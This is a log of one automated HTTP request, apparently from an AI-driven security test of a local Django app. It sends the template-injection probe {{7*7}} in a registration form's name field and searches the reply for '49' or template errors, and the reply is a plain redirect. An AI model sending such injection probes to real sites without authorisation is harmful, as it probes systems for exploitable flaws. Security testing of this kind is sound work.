# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: ssti_register_step1_name_djang
- **Call ID**: 3ELJtwhWkqSbNYwnbUpAUxA4pNS

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: csrftoken=28riKaIYmZS944mHRVXUWTaoQZdyaf6l'
https: auto
keyword: "49"
method: POST
post-params: csrfmiddlewaretoken=WFh7mF3LRSkk7J5rkrH9rNHG3VcfkhPNODyfWFBz3H2j1DhY1cuTdwHUJKfDkmLY&name={{7*7}}&password=testpass1234
redirect-times: 0
regexp-match: 49|TemplateSyntaxError|UndefinedError|Traceback|RuntimeError
show-request: "no"
timeout: 10
url: http://127.0.0.1:32790/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32790/accounts/register/step1/)
[info] request packet (446 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32790
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: csrftoken=28riKaIYmZS944mHRVXUWTaoQZdyaf6l
Content-Type: application/x-www-form-urlencoded
Content-Length: 129

csrfmiddlewaretoken=WFh7mF3LRSkk7J5rkrH9rNHG3VcfkhPNODyfWFBz3H2j1DhY1cuTdwHUJKfDkmLY&name=%7B%7B7%2A7%7D%7D&password=testpass1234
[info] remote 127.0.0.1:32790 is open
[info] dns: 150ns, connect: 209.301µs, server: 19.330942ms, total: 19.956017ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-583162532.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Thu, 28 May 2026 07:08:54 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=w658zzlvph8vlrhb8c17jp3ifabcmsb4; expires=Thu, 11 Jun 2026 07:08:54 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


[info] searching keyword pattern: 49
[info] searching regexp pattern: 49|TemplateSyntaxError|UndefinedError|Traceback|RuntimeError
``````````

## STDERR

(empty)
